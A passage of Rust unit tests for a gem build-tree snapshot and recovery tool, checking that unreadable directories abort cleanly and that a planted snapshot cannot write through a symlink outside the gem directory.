            std::fs::set_permissions(path, std::fs::Permissions::from_mode(mode)).unwrap()
        };

        // A dir of the gem's tree that cannot be listed: no snapshot is
        // taken of the rest, since undoing a build from it would remove
        // nothing it does not show, and put back nothing it does not hold.
        let hidden = copy.gem_dir.join("ext/a");
        mode(&hidden, 0o000);
        let taken = snapshot_tree(&copy, &probe.extension_dir, &record_paths());
        mode(&hidden, 0o755);
        let why = taken
            .err()
            .expect("a partial snapshot was taken")
            .to_string();
        assert!(why.contains("could not be listed"), "{why}");
        let dir = tree_snapshot_path(&probe.extension_dir);
        assert!(!dir.exists() && !tree_snapshot_stage(&dir).exists());

        // A snapshot whose copies cannot be listed: read as holding none,
        // it would have every file of the gem removed.
        let snapshot = snapshot_tree(&copy, &probe.extension_dir, &record_paths()).unwrap();
        build_in_tree(&copy, &probe);
        let built = tree_bytes(&copy.gem_dir);
        let copies = snapshot.dir.join(SNAPSHOT_TREE);
        mode(&copies, 0o000);
        let restored = restore_tree(&copy, &snapshot.dir);
        mode(&copies, 0o755);
        let why = restored.unwrap_err().to_string();
        assert!(why.contains("could not be listed"), "{why}");
        assert_eq!(
            tree_bytes(&copy.gem_dir),
            built,
            "the gem's files were removed"
        );
        assert!(
            snapshot.dir.is_dir(),
            "the snapshot is kept for the next run"
        );
        restore_tree(&copy, &snapshot.dir).unwrap();
        assert_eq!(tree_bytes(&copy.gem_dir), installed);
    }

    /// A gem home can come from the repository being scanned, and recovery
    /// runs before anything else is looked at. A snapshot planted beside a
    /// parked build, naming a file under a link in the gem dir, writes
    /// nothing through that link: no file is created or replaced outside
    /// the gem dir, and none of the gem's own is removed.
    #[cfg(unix)]
    #[test]
    fn a_planted_tree_snapshot_writes_nothing_through_a_link() {
        let tmp = tempfile::tempdir().unwrap();
        let (copy, probe) = in_tree_gem(tmp.path());
        let installed = tree_bytes(&copy.gem_dir);
        let outside = tmp.path().join("outside");
        std::fs::create_dir_all(&outside).unwrap();
        std::fs::write(outside.join("existing"), b"mine").unwrap();
        std::fs::create_dir_all(parked_build_path(&probe.extension_dir)).unwrap();
        let planted = tree_snapshot_path(&probe.extension_dir);
        std::fs::create_dir_all(planted.join(SNAPSHOT_TREE).join("out")).unwrap();
        for name in ["created", "existing"] {
            let file = planted.join(SNAPSHOT_TREE).join("out").join(name);
            std::fs::write(file, b"planted").unwrap();
        }
        std::fs::write(planted.join(SNAPSHOT_LEFT), b"[]").unwrap();
        std::os::unix::fs::symlink(&outside, copy.gem_dir.join("out")).unwrap();

        let why = recover_interrupted_rebuild_sync(&copy, Some("lib"))
            .unwrap_err()
            .to_string();
        assert!(
            why.contains("is a symlink") && why.contains("out/created"),
            "{why}"
        );
        assert!(
            !outside.join("created").exists(),
            "written through the link"
        );
        assert_eq!(std::fs::read(outside.join("existing")).unwrap(), b"mine");
        assert_eq!(
            tree_bytes(&copy.gem_dir),
            installed,
            "the gem's own files were removed"
        );
    }
}
